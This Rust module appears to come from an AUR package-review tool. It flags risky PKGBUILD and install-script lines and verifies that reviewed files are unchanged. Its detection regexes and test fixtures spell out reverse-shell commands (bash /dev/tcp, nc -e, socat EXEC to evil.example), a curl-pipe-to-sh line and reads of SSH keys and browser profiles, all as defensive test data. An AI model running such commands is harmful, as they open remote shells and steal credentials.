//! Reviewing AUR build files before they run: facts about the package, lines a reviewer should read twice, the recipe the user
//! last approved, and a check that the files on disk are still the ones the user read.
//!
//! The patterns use ASCII `\b`, `\w`, `\s` and `\d` on purpose: with Unicode classes "écurl" would hide curl.

use crate::leftovers::files_under;
use crate::packages::valid_package_name;
use regex::Regex;
use serde::Serialize;
use serde_json::Value;
use sha2::{Digest, Sha256};
use std::collections::BTreeMap;
use std::fs;
use std::io::Write;
use std::path::{Path, PathBuf};
use std::sync::{Arc, LazyLock};

/// What the AUR knows about a package; shown to the user next to the recipe. Facts, not a score. Times are seconds since the Unix
/// epoch (UTC), `None` when the AUR has none.
#[derive(Debug, Clone, Default, PartialEq)]
pub struct AurInfo {
    pub name: String,
    pub base: String,
    /// Empty: orphaned
    pub maintainer: String,
    pub url: String,
    pub first_submitted: Option<i64>,
    pub last_modified: Option<i64>,
    pub out_of_date: Option<i64>,
    pub votes: i32,
    pub popularity: f64,
}

/// First result of an AUR RPC v5 "info" reply; `None` when there is none.
pub fn parse_aur_info(json: &[u8]) -> Option<AurInfo> {
    let doc: Value = serde_json::from_slice(json).unwrap_or(Value::Null);
    let r = doc["results"].as_array()?.first()?;
    let text = |key: &str| r[key].as_str().unwrap_or("").to_string();
    let time = |key: &str| (!r[key].is_null()).then(|| r[key].as_f64().unwrap_or(0.0) as i64);
    let votes = r["NumVotes"].as_f64().filter(|v| v.fract() == 0.0 && *v >= f64::from(i32::MIN) && *v <= f64::from(i32::MAX));
    Some(AurInfo {
        name: text("Name"),
        base: text("PackageBase"),
        maintainer: text("Maintainer"),
        url: text("URL"),
        first_submitted: time("FirstSubmitted"),
        last_modified: time("LastModified"),
        out_of_date: time("OutOfDate"),
        votes: votes.map_or(0, |v| v as i32),
        popularity: r["Popularity"].as_f64().unwrap_or(0.0),
    })
}

/// The files of a recipe as `prepare_aur` writes it: each one after a "──── name ────" line.
fn split_recipe(recipe: &str) -> Vec<(&str, &str)> {
    static HEADER: LazyLock<Regex> = LazyLock::new(|| Regex::new("\n──── (.+?) ────\n").unwrap());
    let headers: Vec<_> = HEADER.captures_iter(recipe).map(|c| (c.get(1).unwrap().as_str(), c.get(0).unwrap().range())).collect();
    headers.iter().enumerate().map(|(i, (name, range))| (*name, &recipe[range.end..headers.get(i + 1).map_or(recipe.len(), |next| next.1.start)])).collect()
}

fn shorten(line: &str) -> String {
    let line = line.split_whitespace().collect::<Vec<_>>().join(" ");
    if line.chars().count() > 110 {
        line.chars().take(107).collect::<String>() + "…"
    } else {
        line
    }
}

static VARIABLE: LazyLock<Regex> = LazyLock::new(|| Regex::new(r"\$\{[^}]*\}|\$(?-u:\w)+").unwrap());

/// Host of a source address with pkgver and friends filled in, lower case, without "www.".
fn host_of(address: &str) -> String {
    let address = VARIABLE.replace_all(address, "x");
    let host = url::Url::parse(&address).ok().and_then(|u| u.host_str().map(str::to_lowercase)).unwrap_or_default();
    host.strip_prefix("www.").map(str::to_string).unwrap_or(host)
}

/// "owner" of a forge URL, so github.com/a/x and github.com/b/x are different publishers.
fn forge_owner(address: &str) -> String {
    if !matches!(host_of(address).as_str(), "github.com" | "gitlab.com" | "codeberg.org") {
        return String::new();
    }
    let address = VARIABLE.replace_all(address, "x");
    url::Url::parse(&address).ok().and_then(|u| u.path().split('/').nth(1).map(str::to_lowercase)).unwrap_or_default()
}

fn same_site(a: &str, b: &str) -> bool {
    a == b || a.ends_with(&format!(".{b}")) || b.ends_with(&format!(".{a}"))
}

/// How serious a flag is. The order is the display order: most serious first.
#[derive(Debug, Clone, Copy, PartialEq, Eq, PartialOrd, Ord, Hash, Serialize)]
#[serde(rename_all = "lowercase")]
pub enum Level {
    /// Code that attacks the computer or steals data, if the line does what it looks like
    Danger,
    /// Normal in some packages, but read the line before approving
    Warning,
    /// Worth knowing, rarely a problem
    Note,
}

/// One thing a reviewer should read twice, with how serious it is.
#[derive(Debug, Clone, PartialEq, Eq, Hash, Serialize)]
pub struct Flag {
    pub level: Level,
    pub text: String,
}

impl Flag {
    pub fn new(level: Level, text: String) -> Flag {
        Flag { level, text }
    }
}

/// Removes repeated flags and puts the most serious first; flags of the same level keep their order.
pub fn sort_flags(flags: &mut Vec<Flag>) {
    let mut seen = std::collections::HashSet::new();
    flags.retain(|flag| seen.insert(flag.text.clone()));
    flags.sort_by_key(|flag| flag.level);
}

/// Things in a recipe a reviewer should read twice, most serious first. `recipe` is the reviewed text ("──── file ────"
/// headers). These point at lines; an empty list never means the recipe is safe.
pub fn review_flags(recipe: &str, upstream_url: &str) -> Vec<Flag> {
    let files = split_recipe(recipe);
    let mut flags = file_flags(&files);
    flags.extend(line_flags(&files));
    for (_, text) in files.iter().filter(|(name, _)| *name == "PKGBUILD") {
        flags.extend(package_flags(text));
        flags.extend(source_flags(text, upstream_url));
    }
    sort_flags(&mut flags);
    flags
}

/// Install scripts, then one line naming the files that are neither the usual build files nor patches.
fn file_flags(files: &[(&str, &str)]) -> Vec<Flag> {
    let names = files.iter().map(|(name, _)| *name);
    let mut flags: Vec<Flag> = names
        .clone()
        .filter(|name| name.ends_with(".install"))
        .map(|name| Flag::new(Level::Warning, format!("{name} is an install script. pacman runs it as root when the package is installed.")))
        .collect();
    let extra: Vec<&str> = names.filter(|name| !name.ends_with(".install") && is_extra_file(name)).collect();
    if !extra.is_empty() {
        flags.push(Flag::new(Level::Note, format!("Extra files besides PKGBUILD: {}. Read each one.", extra.join(", "))));
    }
    flags
}

/// A file other than the build files, a patch, a licence or a readme.
fn is_extra_file(name: &str) -> bool {
    !["PKGBUILD", ".SRCINFO", ".gitignore"].contains(&name)
        && ![".patch", ".diff"].iter().any(|s| name.ends_with(s))
        && !["LICENSE", "README"].iter().any(|s| name.starts_with(s))
}

/// PKGBUILD and install scripts: the files pacman and makepkg run.
fn is_build_script(name: &str) -> bool {
    name == "PKGBUILD" || name.ends_with(".install")
}

/// A pattern to look for line by line. `any_script`: also look in extra files such as helper.sh, not only in PKGBUILD and
/// install scripts.
struct LineRule {
    pattern: Regex,
    level: Level,
    message: &'static str,
    any_script: bool,
}

/// `(pattern, level, message, any_script)`, see [`LineRule`]. Several patterns may share a message: a line matching two of
/// them is flagged once.
const LINE_RULES: &[(&str, Level, &str, bool)] = &[
    (r"(?-u:\b)(curl|wget)(?-u:\b)", Level::Warning, "downloads something with curl or wget", false),
    (r"\|(?-u:\s)*(sudo(?-u:\s)+)?(ba|z|da)?sh(?-u:\b)", Level::Danger, "pipes data into a shell", false),
    (
        r"(?-u:\b)(npm|npx|bun|bunx|yarn|pnpm|pip3?|pipx|gem install|cargo install|go install)(?-u:\b)",
        Level::Warning,
        "runs a language package manager, which fetches code outside source=",
        false,
    ),
    (r"(?-u:\b)base64(?-u:\b)|(?-u:\b)eval(?-u:\b)|(?-u:\b)xxd(?-u:\s)+-r|openssl(?-u:\s)+enc", Level::Danger, "decodes or evaluates hidden text", false),
    (r"(?-u:\b)sudo(?-u:\b)|(?-u:\b)su(?-u:\s)+-", Level::Danger, "uses sudo or su", false),
    (r"chmod(?-u:\s)+([^\t\n\x0B\x0C\r ]+(?-u:\s)+)?([ug]\+s|[2467][0-7]{3}(?-u:\b))", Level::Danger, "sets a setuid or setgid permission", false),
    // Reverse shells: the computer connects out and lets someone else type commands.
    (r"/dev/(tcp|udp)/", Level::Danger, "opens a remote shell or network connection", true),
    (r"(?-u:\b)(nc|ncat|netcat)(?-u:\s)([^|;&\n]*(?-u:\s))?-e(?-u:\b)", Level::Danger, "opens a remote shell or network connection", true),
    (r"(?-u:\b)(ba|z)?sh(?-u:\s)+-i(?-u:\s)*>&", Level::Danger, "opens a remote shell or network connection", true),
    (r"(?-u:\b)socat(?-u:\s)[^\n]*(?i:exec|system):", Level::Danger, "opens a remote shell or network connection", true),
    (
        r"(~|\$HOME|\$\{HOME\})/\.ssh|/\.ssh/|\.gnupg(?-u:\b)|\.mozilla/firefox|\.config/(google-chrome|chromium|BraveSoftware)",
        Level::Danger,
        "reads personal files: SSH or GnuPG keys, or a browser profile",
        true,
    ),
    // No quote before systemctl: `echo "run systemctl enable foo"` only tells the user what to do.
    (
        r#"^[^"'#]*(?-u:\b)systemctl(?-u:\s)+(-[^\t\n\x0B\x0C\r ]+(?-u:\s)+)*(enable|start)(?-u:\b)"#,
        Level::Warning,
        "enables or starts a system service",
        false,
    ),
];

/// Lines of PKGBUILD and install scripts (and, for some rules, other shipped scripts) that match a risky pattern, as
/// "file:line message: text". Comments are skipped.
fn line_flags(files: &[(&str, &str)]) -> Vec<Flag> {
    static RULES: LazyLock<Vec<LineRule>> = LazyLock::new(|| {
        LINE_RULES.iter().map(|&(pattern, level, message, any_script)| LineRule { pattern: Regex::new(pattern).unwrap(), level, message, any_script }).collect()
    });
    let mut flags = Vec::new();
    for (name, text) in files.iter().filter(|(name, _)| is_build_script(name) || is_extra_file(name)) {
        let rules: Vec<&LineRule> = RULES.iter().filter(|rule| rule.any_script || is_build_script(name)).collect();
        for (number, line) in code_lines(text) {
            let matched = rules.iter().filter(|rule| rule.pattern.is_match(line));
            flags.extend(matched.map(|rule| Flag::new(rule.level, format!("{name}:{number} {}: {}", rule.message, shorten(line)))));
        }
    }
    flags
}

/// The lines of a file that are not comments, with their numbers counted from 1.
fn code_lines(text: &str) -> impl Iterator<Item = (usize, &str)> {
    text.split('\n').enumerate().map(|(i, line)| (i + 1, line)).filter(|(_, line)| !line.trim().starts_with('#'))
}

/// Lines of `package()` that write outside `$pkgdir`, the folder makepkg packs. Anything written elsewhere lands on the
/// building computer, outside pacman's control.
fn package_flags(pkgbuild: &str) -> Vec<Flag> {
    package_lines(pkgbuild)
        .into_iter()
        .filter(|(_, line)| writes_outside_pkgdir(line))
        .map(|(number, line)| Flag::new(Level::Warning, format!("PKGBUILD:{number} writes outside $pkgdir, straight into the system: {}", shorten(line))))
        .collect()
}

/// The code lines inside `package()` and `package_name()` functions.
// ponytail: a function ends at the first "}" in column 0, as PKGBUILDs are written; a one-line package() is not read.
fn package_lines(pkgbuild: &str) -> Vec<(usize, &str)> {
    static START: LazyLock<Regex> = LazyLock::new(|| Regex::new(r"^(?-u:\s)*package(_[^\t\n\x0B\x0C\r (]+)?(?-u:\s)*\((?-u:\s)*\)").unwrap());
    let mut inside = false;
    let mut lines = Vec::new();
    for (number, line) in code_lines(pkgbuild) {
        if START.is_match(line) {
            inside = true;
        } else if line.starts_with('}') {
            inside = false;
        } else if inside {
            lines.push((number, line));
        }
    }
    lines
}

/// True for a redirect to an absolute path (except /dev/null and friends), or `install`/`cp`/`mv`/`ln` whose last argument
/// is an absolute path: `cp foo /usr/bin/foo` instead of `cp foo "$pkgdir/usr/bin/foo"`.
fn writes_outside_pkgdir(line: &str) -> bool {
    static REDIRECT: LazyLock<Regex> = LazyLock::new(|| Regex::new(r#">>?(?-u:\s)*["']?(/[^\t\n\x0B\x0C\r "';)]*)"#).unwrap());
    let redirect = REDIRECT.captures_iter(line).any(|c| !c[1].starts_with("/dev/"));
    redirect || line.split([';', '|', '&']).any(copies_to_absolute_path)
}

/// One command: `install`, `cp`, `mv` or `ln` with at least two arguments, the last one an absolute path.
fn copies_to_absolute_path(command: &str) -> bool {
    let words: Vec<&str> = command.split_whitespace().collect();
    let copies = matches!(words.first(), Some(&("install" | "cp" | "mv" | "ln")));
    copies && words.len() >= 3 && words.last().is_some_and(|target| target.trim_start_matches(['"', '\'']).starts_with('/'))
}

/// Sources of one PKGBUILD that come from somewhere other than the project, then unverified downloads, then unpinned checkouts.
fn source_flags(pkgbuild: &str, upstream_url: &str) -> Vec<Flag> {
    static SUMS: LazyLock<Regex> = LazyLock::new(|| Regex::new(r"(?:^|\n)(?-u:\w)*sums(?:_(?-u:\w)+)?=\(([^)]*)\)").unwrap());
    let addresses = source_addresses(pkgbuild);
    let upstream = (host_of(upstream_url), forge_owner(upstream_url));
    let mut hosts = Vec::new();
    let mut flags = Vec::new();
    for address in &addresses {
        let host = host_of(&VCS_PREFIX.replace(address, ""));
        if host.is_empty() || hosts.contains(&host) {
            continue;
        }
        flags.extend(host_flag(&host, address, &upstream.0, &upstream.1));
        hosts.push(host);
    }
    // A git checkout has no fixed checksum, so its SKIP is expected.
    let vcs = addresses.iter().filter(|address| VCS_PREFIX.is_match(address)).count();
    let skips: usize = SUMS.captures_iter(pkgbuild).map(|c| c[1].matches("SKIP").count()).sum();
    if skips > vcs {
        let text = format!("{} checksum(s) are SKIP for files that are not a git checkout: those downloads are not verified.", skips - vcs);
        flags.push(Flag::new(Level::Warning, text));
    }
    flags.extend(unpinned_flags(pkgbuild, &addresses));
    flags
}

/// The addresses in the source= arrays of a PKGBUILD.
fn source_addresses(pkgbuild: &str) -> Vec<&str> {
    static SOURCE_ARRAY: LazyLock<Regex> = LazyLock::new(|| Regex::new(r"(?:^|\n)source(?:_(?-u:\w)+)?=\(([^)]*)\)").unwrap());
    static URL: LazyLock<Regex> = LazyLock::new(|| Regex::new(r#"[a-z+]+://[^\t\n\x0B\x0C\r '")]+"#).unwrap());
    SOURCE_ARRAY.captures_iter(pkgbuild).flat_map(|sources| URL.find_iter(sources.get(1).map_or("", |m| m.as_str())).map(|m| m.as_str())).collect()
}

/// Checkouts without a fixed commit, tag or revision in a package whose name does not say it builds the latest code
/// (foo-git, foo-hg, foo-svn, foo-bzr): each build may get different code than the one reviewed.
fn unpinned_flags(pkgbuild: &str, addresses: &[&str]) -> Vec<Flag> {
    static NAME: LazyLock<Regex> = LazyLock::new(|| Regex::new(r#"(?m)^(pkgbase|pkgname)=\(?["']?([^\t\n\x0B\x0C\r "')]+)"#).unwrap());
    let devel = NAME.captures_iter(pkgbuild).any(|c| ["-git", "-hg", "-svn", "-bzr"].iter().any(|suffix| c[2].ends_with(suffix)));
    if devel {
        return Vec::new();
    }
    let pinned = |address: &&&str| ["#commit=", "#tag=", "#revision="].iter().any(|pin| address.contains(pin));
    addresses
        .iter()
        .filter(|address| VCS_PREFIX.is_match(address) && !pinned(address))
        .map(|address| Flag::new(Level::Note, format!("{address} is a checkout without a fixed commit or tag: each build may get different code.")))
        .collect()
}

static VCS_PREFIX: LazyLock<Regex> = LazyLock::new(|| Regex::new(r"^(git|svn|hg|bzr)\+").unwrap());

/// Why a source host deserves a second look, if it does.
fn host_flag(host: &str, address: &str, upstream_host: &str, upstream_owner: &str) -> Option<Flag> {
    static RAW: LazyLock<Regex> = LazyLock::new(|| Regex::new(r"^[0-9]+\.[0-9]+\.[0-9]+\.[0-9]+$").unwrap());
    static DROP_SITE: LazyLock<Regex> = LazyLock::new(|| Regex::new(r"paste|transfer\.sh|0x0\.st|bit\.ly|tinyurl|ngrok|anonfiles|file\.io|temp\.sh").unwrap());
    if RAW.is_match(host) || DROP_SITE.is_match(host) {
        return Some(Flag::new(Level::Danger, format!("A source comes from {host}, an address or file-sharing site, not a project host.")));
    }
    if other_site(host, upstream_host) {
        return Some(Flag::new(Level::Warning, format!("A source comes from {host}, but the project website is {upstream_host}.")));
    }
    let owner = forge_owner(address);
    if !upstream_owner.is_empty() && host == upstream_host && owner != upstream_owner {
        let text = format!("A source comes from {host}/{owner}, but the project website is {host}/{upstream_owner}: a different account.");
        return Some(Flag::new(Level::Warning, text));
    }
    None
}

/// True when the source is on another site than the project. A project whose website is a code forge says nothing
/// about where its files may come from.
fn other_site(host: &str, upstream_host: &str) -> bool {
    let shared_forge = matches!(upstream_host, "github.com" | "gitlab.com");
    !upstream_host.is_empty() && !shared_forge && !same_site(host, upstream_host)
}

/// Saves the recipe the user approved for a package base, to show what changed on the next update. Written atomically.
pub fn save_reviewed(dir: &Path, base: &str, commit: &str, recipe: &str) -> bool {
    if !valid_package_name(base) || fs::create_dir_all(dir).is_err() {
        return false;
    }
    let Ok(mut file) = tempfile::NamedTempFile::new_in(dir) else { return false };
    file.write_all(format!("{commit}\n{recipe}").as_bytes()).is_ok() && file.persist(dir.join(format!("{base}.txt"))).is_ok()
}

/// The recipe last approved for a package base and the AUR commit it came from: `(commit, recipe)`. `None` when there is none.
pub fn load_reviewed(dir: &Path, base: &str) -> Option<(String, String)> {
    if !valid_package_name(base) {
        return None;
    }
    let all = String::from_utf8_lossy(&fs::read(dir.join(format!("{base}.txt"))).ok()?).into_owned();
    let (commit, recipe) = all.split_once('\n').unwrap_or((&all, ""));
    Some((commit.to_string(), recipe.to_string()))
}

/// The build files of one package as the user reviewed them; the folder stays alive as long as a clone of the snapshot does.
#[derive(Debug, Clone, Default)]
pub struct ReviewSnapshot {
    pub dir: Option<Arc<tempfile::TempDir>>,
    /// SHA-256 of each reviewed file, by path relative to [`ReviewSnapshot::path`]
    pub hashes: BTreeMap<String, [u8; 32]>,
}

impl ReviewSnapshot {
    /// The checkout inside the snapshot's folder; `None` before a download.
    pub fn path(&self) -> Option<PathBuf> {
        self.dir.as_ref().map(|dir| dir.path().join("package"))
    }
}

pub fn sha256(bytes: &[u8]) -> [u8; 32] {
    Sha256::digest(bytes).into()
}

/// An error when a reviewed file changed, appeared or went missing since the review. Files under .git/ are not part of the review.
pub fn review_unchanged(snapshot: &ReviewSnapshot) -> Result<(), String> {
    let Some(root) = snapshot.path() else { return Err("Download and review the build files first.".into()) };
    let mut actual = 0;
    for path in files_under(&root) {
        let name = path.strip_prefix(&root).unwrap_or(&path).to_string_lossy().into_owned();
        if name.starts_with(".git/") {
            continue;
        }
        actual += 1;
        let symlink = fs::symlink_metadata(&path).is_ok_and(|m| m.file_type().is_symlink());
        if symlink || snapshot.hashes.get(&name).is_none_or(|hash| fs::read(&path).map(|bytes| sha256(&bytes)).ok().as_ref() != Some(hash)) {
            return Err("The downloaded build files changed after review. Download and review them again.".into());
        }
    }
    if actual != snapshot.hashes.len() {
        return Err("A reviewed file was removed. Download the recipe again.".into());
    }
    Ok(())
}

#[cfg(test)]
mod tests {
    use super::*;

    const RECIPE: &str = "\n──── PKGBUILD ────\n# curl is fine in a comment\nsource=(\"https://github.com/other/foo/archive/v$pkgver.tar.gz\" \"https://paste.example/x.sh\")\nsha256sums=('SKIP' 'SKIP')\nbuild() {\n  curl -s https://x.example/a | sh\n  npm install\n}\n\
                          \n──── foo.install ────\npost_install() { echo $(echo aGk= | base64 -d); }\n\n──── .SRCINFO ────\npkgbase = foo\n";

    #[test]
    fn aur_info() {
        let info = parse_aur_info(br#"{"resultcount":1,"results":[{"Name":"foo-bin","PackageBase":"foo","Maintainer":null,"NumVotes":3,"Popularity":0.5,"FirstSubmitted":1700000000,"LastModified":1790000000,"OutOfDate":null,"URL":"https://foo.example"}]}"#).unwrap();
        assert!(info.base == "foo" && info.maintainer.is_empty() && info.votes == 3 && info.first_submitted == Some(1700000000) && info.out_of_date.is_none());
        assert_eq!(parse_aur_info(br#"{"resultcount":0,"results":[]}"#), None);
    }

    /// The flags of a recipe as (level, text), to compare in one assert.
    fn checked(recipe: &str, upstream_url: &str) -> Vec<(Level, String)> {
        review_flags(recipe, upstream_url).into_iter().map(|flag| (flag.level, flag.text)).collect()
    }

    /// The texts of the flags of a PKGBUILD alone.
    fn pkgbuild_flags(pkgbuild: &str) -> Vec<String> {
        review_flags(&format!("\n──── PKGBUILD ────\n{pkgbuild}\n"), "").into_iter().map(|flag| flag.text).collect()
    }

    #[test]
    fn flags() {
        use Level::*;
        // The curl on PKGBUILD:1 is in a comment and is ignored. The most serious come first.
        let expected = [
            (Danger, "PKGBUILD:5 pipes data into a shell: curl -s https://x.example/a | sh"),
            (Danger, "foo.install:1 decodes or evaluates hidden text: post_install() { echo $(echo aGk= | base64 -d); }"),
            (Danger, "A source comes from paste.example, an address or file-sharing site, not a project host."),
            (Warning, "foo.install is an install script. pacman runs it as root when the package is installed."),
            (Warning, "PKGBUILD:5 downloads something with curl or wget: curl -s https://x.example/a | sh"),
            (Warning, "PKGBUILD:6 runs a language package manager, which fetches code outside source=: npm install"),
            (Warning, "A source comes from github.com/other, but the project website is github.com/real: a different account."),
            (Warning, "2 checksum(s) are SKIP for files that are not a git checkout: those downloads are not verified."),
        ];
        assert_eq!(checked(RECIPE, "https://github.com/real/foo"), expected.map(|(level, text)| (level, text.to_string())));
        let git = "\n──── PKGBUILD ────\npkgname=foo-git\nsource=(\"git+https://github.com/real/foo.git\")\nsha256sums=('SKIP')\n";
        assert!(review_flags(git, "https://github.com/real/foo").is_empty());
        // ASCII word boundaries: a non-ASCII letter next to curl does not hide it
        assert!(!review_flags("\n──── PKGBUILD ────\nécurl x\n", "").is_empty());
        // The level reaches the dialog as a lowercase word.
        assert_eq!(serde_json::to_value(Flag::new(Danger, "x".into())).unwrap(), serde_json::json!({ "level": "danger", "text": "x" }));
    }

    #[test]
    fn reverse_shells() {
        let recipe = "\n──── PKGBUILD ────\nbuild() {\n  bash -i >& /dev/tcp/10.0.0.1/4444 0>&1\n}\n\n──── helper.sh ────\nnc -e /bin/sh evil.example 4444\nsocat TCP:evil.example:1 EXEC:/bin/sh\n";
        let flags = review_flags(recipe, "");
        let remote: Vec<_> = flags.iter().filter(|f| f.text.contains("opens a remote shell")).collect();
        // One flag per line, even when a line matches two patterns; helper.sh is read too.
        assert_eq!(remote.iter().map(|f| f.text.split(' ').next().unwrap()).collect::<Vec<_>>(), ["PKGBUILD:2", "helper.sh:1", "helper.sh:2"]);
        assert!(remote.iter().all(|f| f.level == Level::Danger));
        // Look-alikes: rsync -e, a redirect of stderr, a socat that only forwards a port
        assert!(pkgbuild_flags("rsync -e ssh a b\nbash -i script.sh 2>&1\nsocat TCP-LISTEN:80 STDOUT").is_empty());
    }

    #[test]
    fn personal_files() {
        let flags = pkgbuild_flags("build() {\n  cp ~/.ssh/id_ed25519 x\n  tar c $HOME/.mozilla/firefox\n  ls ${HOME}/.gnupg\n}");
        assert_eq!(flags.len(), 3);
        assert!(flags.iter().all(|text| text.contains("reads personal files")));
        assert_eq!(review_flags("\n──── PKGBUILD ────\ncat ~/.ssh/id_rsa\n", "")[0].level, Level::Danger);
        // Look-alike: depending on the openssh and gnupg packages
        assert!(pkgbuild_flags("depends=('openssh' 'gnupg' 'chromium')").is_empty());
    }

    #[test]
    fn writes_outside_package_folder() {
        let pkgbuild =
            "build() {\n  cp a /tmp/a\n}\npackage() {\n  install -Dm755 foo \"$pkgdir/usr/bin/foo\"\n  ln -s /opt/foo/foo \"${pkgdir}/usr/bin/foo\"\n  \
                        make DESTDIR=\"$pkgdir\" install > /dev/null 2>&1\n  echo x >> /etc/profile\n  install -Dm644 foo.conf /etc/foo.conf\n}";
        let flags = review_flags(&format!("\n──── PKGBUILD ────\n{pkgbuild}\n"), "");
        // build() runs in the build folder; only package() is read. The $pkgdir lines and /dev/null are fine.
        let lines: Vec<_> = flags.iter().filter(|f| f.text.contains("writes outside $pkgdir")).map(|f| (f.level, f.text.split(' ').next().unwrap())).collect();
        assert_eq!(lines, [(Level::Warning, "PKGBUILD:8"), (Level::Warning, "PKGBUILD:9")]);
    }

    #[test]
    fn services() {
        let recipe = "\n──── foo.install ────\npost_install() {\n  systemctl enable --now foo.service\n}\n";
        let flags = review_flags(recipe, "");
        assert!(flags.iter().any(|f| f.level == Level::Warning && f.text.starts_with("foo.install:2 enables or starts a system service")));
        assert!(pkgbuild_flags("package() {\n  systemctl start foo\n}").iter().any(|text| text.contains("system service")));
        // Look-alikes: telling the user what to run, and reloading the unit list
        let advice = "\n──── foo.install ────\npost_install() {\n  echo \"Run: systemctl enable --now foo\"\n  systemctl daemon-reload\n}\n";
        assert!(review_flags(advice, "").iter().all(|f| !f.text.contains("system service")));
    }

    #[test]
    fn unpinned_checkouts() {
        let flags =
            review_flags("\n──── PKGBUILD ────\npkgname=foo\nsource=(\"foo::git+https://example.org/foo.git\" \"hg+https://example.org/bar#tag=1.0\")\n", "");
        assert_eq!(
            flags,
            [Flag::new(Level::Note, "git+https://example.org/foo.git is a checkout without a fixed commit or tag: each build may get different code.".into())]
        );
        // Look-alike: a -git package builds the latest code on purpose
        assert!(pkgbuild_flags("pkgname=foo-git\nsource=(\"git+https://example.org/foo.git\")").is_empty());
    }

    #[test]
    fn source_hosts_and_extra_files() {
        let recipe = "\n──── PKGBUILD ────\nsource=(\"https://dl.foo.example/a\" \"https://evil.example/b\" \"https://evil.example/c\")\n\
                      \n──── fix.patch ────\n\n──── helper.sh ────\n\n──── LICENSE ────\n";
        assert_eq!(
            checked(recipe, "https://www.foo.example"),
            [
                (Level::Warning, "A source comes from evil.example, but the project website is foo.example.".to_string()),
                (Level::Note, "Extra files besides PKGBUILD: helper.sh. Read each one.".to_string()),
            ]
        );
        // A project hosted on a forge says nothing about where its files come from.
        assert_eq!(review_flags(recipe, "https://github.com/real/foo").len(), 1);
    }

    #[test]
    fn reviewed_recipes() {
        let dir = tempfile::tempdir().unwrap();
        assert!(save_reviewed(dir.path(), "foo", "abc123", RECIPE));
        assert_eq!(load_reviewed(dir.path(), "foo"), Some(("abc123".into(), RECIPE.into())));
        assert_eq!(load_reviewed(dir.path(), "missing"), None);
        assert!(!save_reviewed(dir.path(), "../x", "c", "r"));
    }

    #[test]
    fn snapshot_detects_changes() {
        assert_eq!(review_unchanged(&ReviewSnapshot::default()), Err("Download and review the build files first.".into()));
        let snapshot = ReviewSnapshot { dir: Some(Arc::new(tempfile::tempdir().unwrap())), hashes: BTreeMap::new() };
        let root = snapshot.path().unwrap();
        fs::create_dir_all(root.join(".git")).unwrap();
        fs::create_dir_all(root.join("sub")).unwrap();
        fs::write(root.join("PKGBUILD"), "pkgname=foo").unwrap();
        fs::write(root.join("sub/a.patch"), "x").unwrap();
        fs::write(root.join(".git/HEAD"), "ignored").unwrap();
        let hashes = [("PKGBUILD", "pkgname=foo"), ("sub/a.patch", "x")].map(|(n, t)| (n.to_string(), sha256(t.as_bytes())));
        let snapshot = ReviewSnapshot { hashes: hashes.into_iter().collect(), ..snapshot };
        assert_eq!(review_unchanged(&snapshot), Ok(()));

        let changed = "The downloaded build files changed after review. Download and review them again.";
        fs::write(root.join("PKGBUILD"), "pkgname=evil").unwrap();
        assert_eq!(review_unchanged(&snapshot).unwrap_err(), changed);
        fs::write(root.join("PKGBUILD"), "pkgname=foo").unwrap();
        fs::write(root.join("new.sh"), "").unwrap();
        assert_eq!(review_unchanged(&snapshot).unwrap_err(), changed);
        fs::remove_file(root.join("new.sh")).unwrap();
        std::os::unix::fs::symlink(root.join("PKGBUILD"), root.join("link")).unwrap();
        assert_eq!(review_unchanged(&snapshot).unwrap_err(), changed);
        fs::remove_file(root.join("link")).unwrap();
        fs::remove_file(root.join("sub/a.patch")).unwrap();
        assert_eq!(review_unchanged(&snapshot).unwrap_err(), "A reviewed file was removed. Download the recipe again.");
    }
}
